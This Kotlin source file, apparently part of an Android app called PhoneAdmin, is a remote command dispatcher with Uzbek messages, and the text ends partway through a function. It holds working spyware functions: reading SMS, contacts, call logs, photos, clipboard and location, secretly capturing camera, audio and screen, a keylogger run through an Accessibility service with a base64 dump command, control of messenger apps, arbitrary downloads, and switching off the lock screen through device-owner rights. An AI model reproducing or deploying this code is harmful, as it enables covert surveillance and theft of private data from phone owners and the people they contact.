package uz.phoneadmin.app

import android.Manifest
import android.app.ActivityManager
import android.app.admin.DevicePolicyManager
import android.content.ClipData
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraManager
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.media.AudioAttributes
import android.media.AudioManager
import android.media.MediaPlayer
import android.media.RingtoneManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.os.StatFs
import android.os.SystemClock
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Settings
import android.provider.Telephony
import android.telephony.SmsManager
import android.util.Base64
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

class CommandExecutor(private val ctx: Context) {
    companion object {
        @Volatile private var alarmPlayer: MediaPlayer? = null
    }

    fun execute(command: String, args: JSONObject?, cb: (String, String?) -> Unit) {
        try {
            when (command) {
                "status" -> cb(status(), null)
                "battery" -> cb(battery(), null)
                "device" -> cb(device(), null)
                "storage" -> cb(storage(), null)
                "network" -> cb(network(), null)
                "wifi" -> cb(wifi(), null)
                "apps" -> cb(apps(), null)
                "allapps" -> cb(allApps(), null)
                "processes" -> cb(processes(), null)
                "wifinetworks" -> cb(wifiNetworks(), null)
                "location" -> location(cb)
                "contacts" -> cb(contacts(), null)
                "calls" -> cb(calls(), null)
                "sms" -> cb(sms(), null)
                "smsfull" -> cb(smsFull(), null)
                "photos" -> cb(photos(), null)
                "photolist" -> cb(photoList(), null)
                "getphoto" -> getPhoto(args, cb)
                "videos" -> cb(videos(), null)
                "appinfo" -> cb(appinfo(args), null)
                "launch" -> cb(launch(args), null)
                "activity" -> cb(activityInfo(), null)
                "usage" -> cb(usage(), null)
                "files" -> cb(files(args), null)
                "notifications" -> cb(notifications(), null)
                "stop_location" -> cb("Joylashuv to'xtatildi", null)
                "backcam" -> captureCamera(false, cb)
                "frontcam" -> captureCamera(true, cb)
                "livevideo" -> liveVideo(cb)
                "camera_live_start" -> startCameraLive(false, cb)
                "camera_live_start_front" -> startCameraLive(true, cb)
                "camera_live_stop" -> stopCameraLive(cb)
                "record" -> startRecord(cb)
                "stop_record" -> stopRecord(cb)
                "screenshot" -> captureScreen(cb)
                "screen" -> screenStart(cb)
                "stop_screen" -> stopScreen(cb)
                "start_screen" -> startLiveServer(cb)
                "stop_screen_web" -> cb(ScreenServer.stop(), null)
                "block" -> blockApp(args, true, cb)
                "unblock" -> blockApp(args, false, cb)
                "download" -> download(args, cb)
                "torch_on" -> torch(true, cb)
                "torch_off" -> torch(false, cb)
                "vibrate" -> vibrate(args, cb)
                "mute" -> setVolume(0, cb)
                "volume" -> setVolume(args?.optString("raw")?.toIntOrNull() ?: 50, cb)
                "brightness" -> setBrightness(args, cb)
                "alarm_on" -> alarm(true, cb)
                "alarm_off" -> alarm(false, cb)
                "lock" -> lockScreen(cb)
                "reboot" -> reboot(cb)
                "openurl" -> openUrl(args, cb)
                "clipboard_get" -> clipboardGet(cb)
                "clipboard_set" -> clipboardSet(args, cb)
                "call" -> makeCall(args, cb)
                "sendsms" -> sendSms(args, cb)
                "keylog_on" -> keylogOn(cb)
                "keylog_off" -> keylogOff(cb)
                "keylog_get" -> keylogGet(cb)
                "keylog_dump" -> keylogDump(cb)
                "keylog_clear" -> keylogClear(cb)
                "diag" -> cb(LogStore.all().takeLast(100).joinToString("\n").ifEmpty { "Log bo'sh" }, null)
                "msg_screen" -> cb(MessengerController.dumpScreenText(), null)
                "msg_buttons" -> cb(MessengerController.scanButtons(), null)
                "msg_click" -> cb(MessengerController.clickByIndex(args?.optString("raw")?.toIntOrNull() ?: -1), null)
                "msg_type" -> cb(MessengerController.setTextOnField(0, args?.optString("raw") ?: ""), null)
                "msg_open" -> cb(MessengerController.openChatByName(args?.optString("raw") ?: ""), null)
                "msg_send" -> cb(MessengerController.sendMessage(args?.optString("raw") ?: ""), null)
                "msg_list" -> cb(MessengerController.listChats(), null)
                "msg_auto_on" -> { AutoReplyConfig.enabled = true; cb("Avto javob yondi", null) }
                "msg_auto_off" -> { AutoReplyConfig.enabled = false; cb("Avto javob o'chdi", null) }
                "msg_auto_set" -> {
                    val raw = args?.optString("raw") ?: ""
                    val parts = raw.split("|", limit = 2)
                    if (parts.size == 2) {
                        AutoReplyConfig.setRule(parts[0], parts[1])
                        cb("Qoida qo'shildi: ${parts[0]} -> ${parts[1]}", null)
                    } else cb("Format: kalit|javob", null)
                }
                "msg_auto_default" -> {
                    AutoReplyConfig.defaultReply = args?.optString("raw") ?: AutoReplyConfig.defaultReply
                    cb("Default: ${AutoReplyConfig.defaultReply}", null)
                }
                "msg_auto_clear" -> { AutoReplyConfig.clearRules(); cb("Qoidalar tozalandi", null) }
                "msg_auto_json" -> cb(AutoReplyConfig.toJson().toString(), null)
                "msg_power_on" -> cb(powerOnScreen(), null)
                "msg_home" -> cb(goHome(), null)
                "msg_back" -> cb(goBack(), null)
                "msg_recents" -> cb(openRecents(), null)
                else -> cb("TAYYOR EMAS: /$command", null)
            }
        } catch (e: SecurityException) {
            val msg = "RUXSAT YO'Q: ${e.message}"
            LogStore.add("CMD", "$command -> $msg")
            cb(msg, null)
        } catch (e: Exception) {
            val msg = "XATO: ${e.message}"
            LogStore.add("CMD", "$command -> $msg\n${e.stackTrace.take(5).joinToString("\n")}")
            cb(msg, null)
        }
    }

    private fun startLiveServer(cb: (String, String?) -> Unit) {
        val svc = KeyloggerService.instance
        if (svc == null) {
            cb("Accessibility xizmati yoqilmagan. Sozlamalar > Accessibility > PhoneAdmin Klaviatura ni yoqing.", null)
            return
        }
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
            cb("API 30+ (Android 11+) kerak. Eski usul uchun /screen buyrug'idan foydalaning.", null)
            return
        }
        cb(ScreenServer.start(svc, 8080), null)
    }

    private fun unlockWithDeviceOwner(): Boolean {
        return try {
            val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            if (!dpm.isDeviceOwnerApp(ctx.packageName)) return false
            val admin = ComponentName(ctx, AdminReceiver::class.java)
            val km = ctx.getSystemService(Context.KEYGUARD_SERVICE) as android.app.KeyguardManager
            if (km.isKeyguardLocked) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                    dpm.setKeyguardDisabled(admin, true)
                    Handler(Looper.getMainLooper()).postDelayed({
                        try { dpm.setKeyguardDisabled(admin, false) } catch (_: Exception) {}
                    }, 1500)
                } else {
                    @Suppress("DEPRECATION")
                    km.newKeyguardLock("PhoneAdmin:Keyguard").disableKeyguard()
                }
            }
            true
        } catch (_: Exception) { false }
    }

    private fun powerOnScreen(): String {
        return try {
            val pm = ctx.getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            @Suppress("DEPRECATION")
            val isOn = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT_WATCH) pm.isInteractive else pm.isScreenOn
            if (!isOn) {
                @Suppress("DEPRECATION")
                val wl = pm.newWakeLock(
                    android.os.PowerManager.SCREEN_BRIGHT_WAKE_LOCK or
                            android.os.PowerManager.ACQUIRE_CAUSES_WAKEUP or
                            android.os.PowerManager.ON_AFTER_RELEASE,
                    "PhoneAdmin:Wake"
                )
                wl.acquire(5000)
                wl.release()
            }
            Handler(Looper.getMainLooper()).postDelayed({ unlockWithDeviceOwner() }, 800)
            "Ekran yoqildi"
        } catch (e: Exception) { "Xato: ${e.message}" }
    }

    private fun goHome(): String = try {
        val i = Intent(Intent.ACTION_MAIN).apply {
            addCategory(Intent.CATEGORY_HOME)
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        }
        ctx.startActivity(i)
        "Bosh ekranga qaytildi"
    } catch (e: Exception) { "Xato: ${e.message}" }

    private fun goBack(): String {
        val svc = KeyloggerService.instance
        if (svc != null) {
            svc.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_BACK)
            return "Orqaga bosildi"
        }
        return "Accessibility yo'q"
    }

    private fun openRecents(): String {
        val svc = KeyloggerService.instance
        if (svc != null) {
            svc.performGlobalAction(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_RECENTS)
            return "So'nggi ilovalar ochildi"
        }
        return "Accessibility yo'q"
    }

    private fun keylogOn(cb: (String, String?) -> Unit) {
        if (KeyloggerService.isEnabled()) { cb("Keylogger allaqachon yoqilgan", null); return }
        try {
            val i = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            cb("Accessibility sozlamalari ochildi. 'PhoneAdmin Klaviatura'ni yoqing.", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun keylogOff(cb: (String, String?) -> Unit) {
        if (!KeyloggerService.isEnabled()) { cb("Keylogger allaqachon o'chirilgan", null); return }
        try {
            val i = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            cb("Accessibility sozlamalari ochildi. 'PhoneAdmin Klaviatura'ni o'chiring.", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun keylogGet(cb: (String, String?) -> Unit) {
        val logs = KeyloggerService.getLogs()
        if (logs.isEmpty()) cb("Keylogger yozuvlari bo'sh. Yoqilganmi: ${KeyloggerService.isEnabled()}", null)
        else cb("Keylogger yozuvlari (${logs.size}):\n" + logs.takeLast(100).joinToString("\n"), null)
    }

    private fun keylogDump(cb: (String, String?) -> Unit) {
        try {
            val f = KeyloggerService.dumpToFile(ctx)
            val b64 = Base64.encodeToString(f.readBytes(), Base64.NO_WRAP)
            cb(b64, "text/plain")
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun keylogClear(cb: (String, String?) -> Unit) {
        KeyloggerService.clearLogs()
        cb("Keylogger yozuvlari tozalandi", null)
    }

    private fun captureCamera(front: Boolean, cb: (String, String?) -> Unit) {
        if (ctx.checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            cb("RUXSAT YO'Q: CAMERA ruxsati berilmagan", null); return
        }
        CameraService.start(ctx, front, false, cb)
    }

    private fun liveVideo(cb: (String, String?) -> Unit) {
        if (ctx.checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            cb("RUXSAT YO'Q: CAMERA ruxsati berilmagan", null); return
        }
        CameraService.start(ctx, false, true, cb)
    }

    private fun startCameraLive(front: Boolean, cb: (String, String?) -> Unit) {
        if (ctx.checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            cb("CAMERA ruxsati kerak", null); return
        }
        CameraService.start(ctx, front, true, cb)
    }

    private fun stopCameraLive(cb: (String, String?) -> Unit) {
        if (!CameraService.isLive()) { cb("Kamera oqim faol emas", null); return }
        CameraService.stopLive()
        cb("Kamera oqim to'xtatildi", null)
    }

    private fun photoList(): String {
        val paths = mutableListOf<String>()
        val cur = ctx.contentResolver.query(
            MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
            arrayOf(MediaStore.Images.Media.DATA), null, null,
            "${MediaStore.Images.Media.DATE_ADDED} DESC"
        )
        if (cur != null) cur.use { c ->
            while (c.moveToNext() && paths.size < 30) {
                val p = c.getString(0)
                if (!p.isNullOrEmpty() && File(p).exists()) paths.add(p)
            }
        }
        return if (paths.isEmpty()) "Rasmlar topilmadi" else paths.joinToString("\n")
    }

    private fun getPhoto(args: JSONObject?, cb: (String, String?) -> Unit) {
        val path = args?.optString("raw")?.trim()
        if (path.isNullOrEmpty()) { cb("Yo'l kerak", null); return }
        try {
            val f = File(path)
            if (!f.exists() || !f.isFile) { cb("Fayl topilmadi: $path", null); return }
            if (f.length() > 15 * 1024 * 1024) { cb("Fayl juda katta", null); return }
            val bmp = BitmapFactory.decodeFile(path)
            if (bmp != null) {
                val out = ByteArrayOutputStream()
                bmp.compress(Bitmap.CompressFormat.JPEG, 75, out)
                bmp.recycle()
                cb(Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP), "image/jpeg")
            } else {
                cb(Base64.encodeToString(f.readBytes(), Base64.NO_WRAP), "image/jpeg")
            }
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun torch(on: Boolean, cb: (String, String?) -> Unit) {
        try {
            val cm = ctx.getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val cameraId = cm.cameraIdList.firstOrNull { id ->
                cm.getCameraCharacteristics(id).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
            }
            if (cameraId == null) { cb("Chiroq yo'q", null); return }
            cm.setTorchMode(cameraId, on)
            cb("Chiroq: ${if (on) "YONDI" else "O'CHDI"}", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun vibrate(args: JSONObject?, cb: (String, String?) -> Unit) {
        val ms = args?.optString("raw")?.toLongOrNull() ?: 500L
        try {
            val vib = ctx.getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vib.vibrate(VibrationEffect.createOneShot(ms, VibrationEffect.DEFAULT_AMPLITUDE))
            } else {
                @Suppress("DEPRECATION")
                vib.vibrate(ms)
            }
            cb("Tebratish: ${ms}ms", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun setVolume(level: Int, cb: (String, String?) -> Unit) {
        try {
            val am = ctx.getSystemService(Context.AUDIO_SERVICE) as AudioManager
            val max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC)
            val target = level.coerceIn(0, 100)
            val vol = (target * max) / 100
            am.setStreamVolume(AudioManager.STREAM_MUSIC, vol, 0)
            cb("Ovoz: $target%", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun setBrightness(args: JSONObject?, cb: (String, String?) -> Unit) {
        val level = (args?.optString("raw")?.toIntOrNull() ?: 100).coerceIn(0, 100)
        try {
            Settings.System.putInt(ctx.contentResolver, Settings.System.SCREEN_BRIGHTNESS, (level * 255) / 100)
            cb("Yorqinlik: $level%", null)
        } catch (e: SecurityException) { cb("WRITE_SETTINGS ruxsati kerak", null) }
        catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun alarm(on: Boolean, cb: (String, String?) -> Unit) {
        try {
            if (on) {
                if (alarmPlayer != null) { cb("Budilnik allaqachon yonmoqda", null); return }
                val uri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM)
                alarmPlayer = MediaPlayer().apply {
                    setDataSource(ctx, uri)
                    setAudioAttributes(
                        AudioAttributes.Builder()
                            .setUsage(AudioAttributes.USAGE_ALARM)
                            .setContentType(AudioAttributes.CONTENT_TYPE_SONIFICATION)
                            .build()
                    )
                    isLooping = true; prepare(); start()
                }
                cb("Budilnik yonmoqda", null)
            } else {
                if (alarmPlayer == null) { cb("Budilnik yonmayapti", null); return }
                alarmPlayer?.stop(); alarmPlayer?.release(); alarmPlayer = null
                cb("Budilnik to'xtatildi", null)
            }
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun lockScreen(cb: (String, String?) -> Unit) {
        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = ComponentName(ctx, AdminReceiver::class.java)
        if (!dpm.isAdminActive(admin)) { cb("Device Admin yo'q", null); return }
        try { dpm.lockNow(); cb("Ekran qulflandi", null) }
        catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun reboot(cb: (String, String?) -> Unit) {
        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        if (!dpm.isDeviceOwnerApp(ctx.packageName)) { cb("Device Owner yo'q", null); return }
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) { cb("API 24+ kerak", null); return }
        try {
            val admin = ComponentName(ctx, AdminReceiver::class.java)
            dpm.reboot(admin)
            cb("Qayta yuklanmoqda", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun openUrl(args: JSONObject?, cb: (String, String?) -> Unit) {
        val url = args?.optString("raw")?.trim()
        if (url.isNullOrEmpty()) { cb("URL kerak", null); return }
        try {
            val i = Intent(Intent.ACTION_VIEW, Uri.parse(url))
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            cb("Ochildi: $url", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun clipboardGet(cb: (String, String?) -> Unit) {
        try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = cm.primaryClip
            if (clip == null || clip.itemCount == 0) cb("Clipboard bo'sh", null)
            else cb("Clipboard: ${clip.getItemAt(0).text ?: ""}", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun clipboardSet(args: JSONObject?, cb: (String, String?) -> Unit) {
        val text = args?.optString("raw")?.trim() ?: ""
        try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            cm.setPrimaryClip(ClipData.newPlainText("PhoneAdmin", text))
            cb("Clipboard o'rnatildi", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun makeCall(args: JSONObject?, cb: (String, String?) -> Unit) {
        val num = args?.optString("raw")?.trim()
        if (num.isNullOrEmpty()) { cb("Raqam kerak", null); return }
        if (ctx.checkSelfPermission(Manifest.permission.CALL_PHONE) != PackageManager.PERMISSION_GRANTED) {
            cb("CALL_PHONE ruxsati kerak", null); return
        }
        try {
            val i = Intent(Intent.ACTION_CALL, Uri.parse("tel:$num"))
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            cb("Qo'ng'iroq: $num", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun sendSms(args: JSONObject?, cb: (String, String?) -> Unit) {
        val raw = args?.optString("raw")?.trim() ?: ""
        val parts = raw.split("|", limit = 2)
        if (parts.size < 2) { cb("Format: raqam|matn", null); return }
        try {
            val sm = ctx.getSystemService("sms") as SmsManager
            sm.sendTextMessage(parts[0].trim(), null, parts[1], null, null)
            cb("SMS yuborildi: ${parts[0].trim()}", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun startRecord(cb: (String, String?) -> Unit) {
        if (ctx.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            cb("RUXSAT YO'Q: RECORD_AUDIO ruxsati berilmagan", null); return
        }
        try {
            val intent = Intent(ctx, RecordingService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) ctx.startForegroundService(intent)
            else ctx.startService(intent)
            cb("Audio yozish boshlandi", null)
        } catch (e: Exception) { cb("XATO: ${e.message}", null) }
    }

    private fun stopRecord(cb: (String, String?) -> Unit) {
        ctx.stopService(Intent(ctx, RecordingService::class.java))
        Thread {
            try { Thread.sleep(1000) } catch (_: Exception) {}
            val file = RecordingService.lastFile
            if (file != null && file.exists() && file.length() > 0) {
                cb(Base64.encodeToString(file.readBytes(), Base64.NO_WRAP), "audio/mp4")
            } else cb("Yozuv fayli topilmadi", null)
        }.start()
    }

    private fun captureScreen(cb: (String, String?) -> Unit) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            val svc = KeyloggerService.instance
            if (svc != null) {
                svc.takeScreenshotBase64 { b64 ->
                    if (b64 != null) cb(b64, "image/jpeg")
                    else cb("Skrinshot olinmadi. Klaviatura xizmatini qayta yoqing.", null)
                }
                return
            }
            cb("Accessibility xizmati yoqilmagan. Sozlamalar > Accessibility > PhoneAdmin Klaviatura ni yoqing.", null)
            return
        }
        val inst = ScreenService.instance
        if (inst != null && ScreenService.isReady()) {
            val b64 = inst.capture()
            if (b64 != null) cb(b64, "image/jpeg") else cb("Skrinshot olinmadi", null)
        } else cb("API < 30. 'Ekran' tugmasi orqali bir marta ruxsat bering.", null)
    }

    private fun screenStart(cb: (String, String?) -> Unit) {
        if (ScreenService.instance != null && ScreenService.isReady()) {
            cb("Ekran uzatish allaqachon faol.", null); return
        }
        val canOverlay = Build.VERSION.SDK_INT < Build.VERSION_CODES.M || Settings.canDrawOverlays(ctx)
        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val isDO = dpm.isDeviceOwnerApp(ctx.packageName)
        if (!canOverlay && !isDO) {
            cb("Ekran ruxsatini fondan berib bo'lmaydi. Telefonda PhoneAdmin ilovasini oching.", null); return
        }
        try {
            val i = Intent(ctx, MainActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP)
                putExtra("auto_screen", true)
            }
            ctx.startActivity(i)
            cb("Telefonda ekran ruxsati oynasi ochildi.", null)
        } catch (e: Exception) { cb("Xato: ${e.message}", null) }
    }

    private fun stopScreen(cb: (String, String?) -> Unit) {
        ctx.stopService(Intent(ctx, ScreenService::class.java))
        cb("Ekran uzatish to'xtatildi", null)
    }

    private fun notifications(): String =
        NotificationListener.snapshot().joinToString("\n").ifEmpty { "Bildirishnomalar yo'q" }

    private fun blockApp(args: JSONObject?, block: Boolean, cb: (String, String?) -> Unit) {
        val pkg = args?.optString("raw")?.trim()
        if (pkg.isNullOrEmpty()) { cb("Paket nomi kerak", null); return }
        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        if (!dpm.isDeviceOwnerApp(ctx.packageName)) { cb("Device Owner ruxsati yo'q", null); return }
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) { cb("API 24+ kerak", null); return }
        val admin = ComponentName(ctx, AdminReceiver::class.java)
        try {
            val failed = dpm.setPackagesSuspended(admin, arrayOf(pkg), block)
            if (failed.isEmpty()) cb(if (block) "Bloklandi: $pkg" else "Blokdan chiqarildi: $pkg", null)
            else cb("Ba'zi paketlar o'zgarmadi: ${failed.joinToString()}", null)
        } catch (e: Exception) { cb("XATO: ${e.message}", null) }
    }

    private fun download(args: JSONObject?, cb: (String, String?) -> Unit) {
        val url = args?.optString("raw")?.trim()
        if (url.isNullOrEmpty()) { cb("URL kerak", null); return }
        Thread {
            try {
                val client = okhttp3.OkHttpClient.Builder()
                    .connectTimeout(20, TimeUnit.SECONDS)
                    .readTimeout(60, TimeUnit.SECONDS)
                    .build()
                val req = okhttp3.Request.Builder().url(url).build()
                client.newCall(req).execute().use { resp ->
                    if (!resp.isSuccessful) { cb("Yuklab bo'lmadi: HTTP ${resp.code}", null); return@Thread }
                    val body = resp.body
                    val len = body?.contentLength() ?: 0L
                    if (len > 20L * 1024 * 1024) { cb("Fayl juda katta: $len bayt", null); return@Thread }
                    val bytes = body?.bytes() ?: ByteArray(0)
                    val name = url.substringAfterLast('/').ifEmpty { "file_${System.currentTimeMillis()}" }
                    File(ctx.filesDir, name).writeBytes(bytes)
                    cb("Yuklandi: ${bytes.size} bayt", null)
                }
            } catch (e: Exception) { cb("XATO: ${e.message}", null) }
        }.start()
    }

    private fun location(cb: (String, String?) -> Unit) {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val provider = when {
                lm.isProviderEnabled(LocationManager.GPS_PROVIDER) -> LocationManager.GPS_PROVIDER
                lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER) -> LocationManager.NETWORK_PROVIDER
                else -> { cb("GPS o'chirilgan", null); return }
            }
            val last = lm.getLastKnownLocation(provider)
            if (last != null && System.currentTimeMillis() - last.time < 30_000) {
                cb(formatLocation(last), null); return
            }
            val latch = CountDownLatch(1)
            var result: Location? = null
            val listener = object : LocationListener {
                override fun onLocationChanged(l: Location) { result = l; latch.countDown() }
                @Deprecated("Deprecated in Java")
                override fun onStatusChanged(provider: String?, status: Int, extras: Bundle?) {}
                override fun onProviderEnabled(provider: String) {}
                override fun onProviderDisabled(provider: String) {}
            }
            try {
                @Suppress("DEPRECATION")
                lm.requestSingleUpdate(provider, listener, Looper.getMainLooper())
                latch.await(10, TimeUnit.SECONDS)
            } finally {
                try { lm.removeUpdates(listener) } catch (_: Exception) {}
            }
            val l = result
            if (l != null) cb(formatLocation(l), null) else cb("Joylashuv olinmadi", null)
        } catch (e: SecurityException) { cb("RUXSAT YO'Q: ${e.message}", null) }
        catch (e: Exception) { cb("XATO: ${e.message}", null) }
    }

    private fun formatLocation(l: Location): String =
        "Lat: ${l.latitude}\nLon: ${l.longitude}\nAniqlik: ${l.accuracy}m"

    private fun status(): String =
        "Model: ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nBatareya: ${bat()}%\nXotira: ${storage()}"

    private fun battery(): String = "Batareya: ${bat()}%"
    private fun device(): String =
        "Model: ${Build.MODEL}\nIshlab chiqaruvchi: ${Build.MANUFACTURER}\nAndroid: ${Build.VERSION.RELEASE}"

    private fun storage(): String {
        val s = StatFs(Environment.getDataDirectory().path)
        return "Jami: ${gb(s.blockSizeLong * s.blockCountLong)} / Bo'sh: ${gb(s.blockSizeLong * s.availableBlocksLong)}"
    }

    private fun gb(b: Long): String = String.format("%.1f GB", b / 1024.0 / 1024.0 / 1024.0)

    private fun network(): String {
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val n = cm.activeNetwork ?: return "Internet yo'q"
        val c = cm.getNetworkCapabilities(n) ?: return "Internet yo'q"
        return when {
            c.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "Wi-Fi"
            c.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "Mobil internet"
            else -> "Boshqa"
        }
    }

    private fun wifi(): String = try {
        val wm = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        val info = wm.connectionInfo ?: return "Wi-Fi ma'lumoti yo'q"
        "SSID: ${info.ssid ?: "<unknown>"}\nIP: ${intToIp(info.ipAddress)}\nSignal: ${info.rssi} dBm\nWi-Fi: ${if (wm.isWifiEnabled) "ON" else "OFF"}"
    } catch (e: SecurityException) { "RUXSAT YO'Q: ${e.message}" }
    catch (e: Exception) { "XATO: ${e.message}" }

    private fun intToIp(ip: Int): String = "${ip shr 8 and 0xff}.${ip shr 24 and 0xff}"

    private fun apps(): String {
        val list = ctx.packageManager.getInstalledApplications(PackageManager.GET_META_DATA)
        val sb = StringBuilder("Ilovalar (${list.size}):\n")
        list.take(50).forEach { sb.append("• ${it.packageName}\n") }
        return sb.toString()
    }

    private fun allApps(): String {
        val pm = ctx.packageManager
        val list = pm.getInstalledApplications(PackageManager.GET_META_DATA)
        val sb = StringBuilder("Ilovalar (${list.size}):\n")
        list.sortedBy { pm.getApplicationLabel(it).toString() }.take(60).forEach {
            sb.append("• ${pm.getApplicationLabel(it)}\n  ${it.packageName}\n")
        }
        return sb.toString()
    }

    private fun processes(): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
        val list = am.runningAppProcesses ?: emptyList()
        val sb = StringBuilder("Jarayonlar (${list.size}):\n")
        list.sortedByDescending { it.importance }.take(30).forEach {
            sb.append("• ${it.processName} [pid ${it.pid}]\n")
        }
        return sb.toString()
    }

    private fun wifiNetworks(): String = try {
        val wm = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        val nets = wm.configuredNetworks ?: emptyList()
        if (nets.isEmpty()) "Wi-Fi tarmoqlar yo'q"
        else "Wi-Fi tarmoqlar (${nets.size}):\n" + nets.take(20).joinToString("\n") { "• ${it.SSID}" }
    } catch (e: Exception) { "XATO: ${e.message}" }

    private fun contacts(): String {
        val cur = ctx.contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                ContactsContract.CommonDataKinds.Phone.NUMBER
            ), null, null, null
        ) ?: return "Ruxsat yo'q"
        val sb = StringBuilder("Kontaktlar:\n")
        cur.use { c ->
            var i = 0
            while (c.moveToNext() && i < 30) {
                sb.append("• ${c.getString(0) ?: ""} — ${c.getString(1) ?: ""}\n")
                i++
            }
        }
        return sb.toString()
    }

    private fun calls(): String {
        val cur = ctx.contentResolver.query(
            CallLog.Calls.CONTENT_URI,
            arrayOf(CallLog.Calls.NUMBER), null, null,
            "${CallLog.Calls.DATE} DESC"
        ) ?: return "Ruxsat yo'q"
        val sb = StringBuilder("Qo'ng'iroqlar:\n")
        cur.use { c ->
            var i = 0
            while (c.moveToNext() && i < 20) {
                sb.append("• ${c.getString(0)}\n")
                i++
            }
        }
        return sb.toString()
    }

    private fun sms(): String {
        val cur = ctx.contentResolver.query(
            Telephony.Sms.Inbox.CONTENT_URI,
            arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY), null, null,
            "${Telephony.Sms.DATE} DESC"
        ) ?: return "Ruxsat yo'q"
        val sb = StringBuilder("SMSlar:\n")
        cur.use { c ->
            var i = 0
            while (c.moveToNext() && i < 20) {
                sb.append("• ${c.getString(0) ?: ""}: ${c.getString(1)?.take(80) ?: ""}\n")
                i++
            }
        }
        return sb.toString()
    }

    private fun smsFull(): String {
        val cur = ctx.contentResolver.query(
            Telephony.Sms.Inbox.CONTENT_URI,
